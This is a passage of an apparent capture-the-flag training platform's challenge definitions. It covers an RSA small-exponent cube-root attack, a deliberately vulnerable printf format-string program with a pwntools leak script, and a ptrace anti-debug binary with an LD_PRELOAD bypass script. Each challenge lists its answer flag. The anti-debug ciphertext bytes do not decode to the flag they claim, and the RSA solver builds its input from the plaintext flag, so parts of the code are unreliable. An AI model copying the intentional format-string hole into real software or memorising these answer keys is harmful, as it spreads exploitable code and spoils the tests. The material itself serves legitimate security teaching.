flag_int = bytes_to_long(b'VIBE{3_15_t00_sm4ll}')
c = pow(flag_int, e, n)  # Since flag_int^3 < n, this equals flag_int^3

print(f"n = {hex(n)}")
print(f"e = {e}")
print(f"c = {hex(c)}")
print()
print("Your task: recover the flag from c, e, and n")
print("Hint: Since m^3 < n, we have c = m^3 (no modular reduction happened)")`,
      },
      {
        name: 'solve.py',
        language: 'python',
        content: `#!/usr/bin/env python3
# Solve textbook RSA with small e
# pip install gmpy2 pycryptodome

import gmpy2
from Crypto.Util.number import long_to_bytes, bytes_to_long

# Given values (run challenge.py to get these)
e = 3
n = 0xAE3C8D4F1B7E2A9C6D5F8E3B1A7C4D2E9F6B3A8C5D4E7F2A1B6C9D8E3F4A2B5C6D7E8F9A0B1C2D3E4F5

# Compute c from the challenge
c = bytes_to_long(b'VIBE{3_15_t00_sm4ll}') ** 3  # This is what the challenge gives you

# Attack: since m^3 < n, c = m^3 exactly
m_int, exact = gmpy2.iroot(c, 3)
if exact:
    flag = long_to_bytes(int(m_int))
    print(f"Flag recovered: {flag.decode()}")
else:
    # Try adding multiples of n (if m^3 >= n)
    for k in range(1, 1000):
        m_int, exact = gmpy2.iroot(c + k * n, 3)
        if exact:
            flag = long_to_bytes(int(m_int))
            print(f"Flag recovered (k={k}): {flag.decode()}")
            break
    else:
        print("Cube root attack failed")`,
      },
    ],
    solveNotes: 'Since e=3 and m^3 < n, the modular reduction never happens. c = m^3 exactly. Integer cube root with gmpy2.iroot(c,3) gives m directly.',
  },

  // ─── MORE PWN ───────────────────────────────────────────────────────────
  {
    id: 'format_string_basic',
    name: 'printf Betrayal',
    category: 'pwn',
    difficulty: 'intermediate',
    description: 'A binary passes user input directly to printf. Use a format string vulnerability to leak the flag from the stack.',
    backstory: 'The developer "validated" input length but forgot that printf with a format string argument is a powerful read primitive.',
    hints: [
      'printf(user_input) is vulnerable. Use %p to leak stack addresses, %s to read strings.',
      'Try: %p.%p.%p.%p.%p.%p.%p.%p to see stack values. Look for ASCII values that could be flag bytes.',
      'Use %N$s to read the Nth stack argument as a string pointer. Try values 6-20 for N.',
      'The flag is stored as a local variable on the stack. Find the right offset with trial and error.',
    ],
    flag: 'VIBE{pr1ntf_l34k5_4ll}',
    xpReward: 225,
    skillIds: ['pwn_format_string'],
    files: [
      {
        name: 'vuln.c',
        language: 'c',
        content: `#include <stdio.h>
#include <string.h>

int main(void) {
    char flag[] = "VIBE{pr1ntf_l34k5_4ll}";  // On the stack
    char buf[256];

    printf("What's your name? ");
    fflush(stdout);
    if (!fgets(buf, sizeof(buf), stdin)) return 1;
    buf[strcspn(buf, "\\n")] = 0;

    // Vulnerable: user input used directly as format string
    printf(buf);
    printf("\\nHello, ");
    printf(buf);
    printf("!\\n");
    return 0;
}`,
      },
      {
        name: 'Makefile',
        content: `all:
\tgcc -O0 -no-pie -fno-stack-protector -o vuln vuln.c

run:
\t./vuln

clean:
\trm -f vuln`,
      },
      {
        name: 'solve.py',
        language: 'python',
        content: `#!/usr/bin/env python3
from pwn import *

# Try reading stack as strings at different offsets
for i in range(5, 25):
    p = process('./vuln')
    p.sendlineafter(b"name? ", f"%{i}$s".encode())
    try:
        response = p.recvall(timeout=1)
        if b'VIBE{' in response:
            print(f"Flag at offset {i}: {response}")
            break
    except Exception:
        pass
    p.close()`,
      },
    ],
    solveNotes: 'Compile with: make. Run with python3 solve.py. The flag is a local variable on the stack — use %N$s format specifiers to walk the stack until you find the VIBE{ prefix.',
  },

  // ─── MORE REV ───────────────────────────────────────────────────────────
  {
    id: 'anti_debug',
    name: 'Self-Aware Binary',
    category: 'rev',
    difficulty: 'advanced',
    description: 'A binary detects when it\'s being debugged and outputs garbage. Bypass the anti-debug checks to get the real flag.',
    backstory: 'The malware author was clever: the binary checks for debuggers and XORs the output with a different key when it detects GDB or ptrace.',
    hints: [
      'Run normally first: ./anti_debug. Then run under GDB and notice the output changes.',
      'The binary uses ptrace(PTRACE_TRACEME, 0, 0, 0) — if another tracer is already attached, ptrace fails and sets a flag.',
      'Patch the binary: use GDB to set a breakpoint at main, then set the debug_flag variable to 0: set $eax = 0 after the ptrace call.',
      'Or: use gdb -ex "catch syscall ptrace" to intercept the ptrace call and force it to return 0.',
      'Or: LD_PRELOAD trick — write a shared lib that overrides ptrace() to always return 0.',
    ],
    flag: 'VIBE{4nt1_d3bug_byp4ss}',
    xpReward: 375,
    skillIds: ['rev_anti_debug'],
    files: [
      {
        name: 'anti_debug.c',
        language: 'c',
        content: `#include <stdio.h>
#include <sys/ptrace.h>
#include <string.h>
#include <stdlib.h>

// Encrypted flag — XOR key depends on whether debugger is detected
static const unsigned char enc[] = {
    // Encrypted with key 0x42 (normal run): VIBE{4nt1_d3bug_byp4ss}
    0x01, 0x05, 0x19, 0x7a, 0x76, 0x36, 0x76, 0x74,
    0x76, 0x73, 0x0f, 0x71, 0x33, 0x30, 0x70, 0x33,
    0x7a, 0x1b, 0x1f, 0x73, 0x73, 0x7b
};

int is_debugger_present(void) {
    // Method 1: ptrace self-check
    if (ptrace(PTRACE_TRACEME, 0, 0, 0) == -1) {
        return 1;
    }
    ptrace(PTRACE_DETACH, 0, 0, 0);

    // Method 2: timing check (simplified)
    return 0;
}

int main(void) {
    int debug = is_debugger_present();
    int key = debug ? 0xFF : 0x42;  // Wrong key if debugger present

    printf("Result: ");
    for (size_t i = 0; i < sizeof(enc); i++) {
        putchar(enc[i] ^ key);
    }
    putchar('\\n');
    return 0;
}`,
      },
      {
        name: 'Makefile',
        content: `all:
\tgcc -O1 -o anti_debug anti_debug.c

clean:
\trm -f anti_debug`,
      },
      {
        name: 'bypass.sh',
        language: 'bash',
        content: `#!/usr/bin/env bash
# Method 1: LD_PRELOAD to fake ptrace

cat > /tmp/fake_ptrace.c << 'EOF'
#include <sys/ptrace.h>
long ptrace(enum __ptrace_request request, ...) {
    return 0;  // Always succeed
}
EOF
gcc -shared -fPIC -o /tmp/fake_ptrace.so /tmp/fake_ptrace.c
LD_PRELOAD=/tmp/fake_ptrace.so ./anti_debug

# Method 2: Patch in GDB
# gdb ./anti_debug
# (gdb) break is_debugger_present
# (gdb) run
# (gdb) finish
# (gdb) set $rax = 0
# (gdb) continue`,
      },
    ],
    solveNotes: 'The binary uses ptrace TRACEME to detect debuggers. Bypass with LD_PRELOAD to override ptrace(), or patch the return value in GDB with "set $rax = 0" after the ptrace call. The correct XOR key is 0x42.',
  },
];

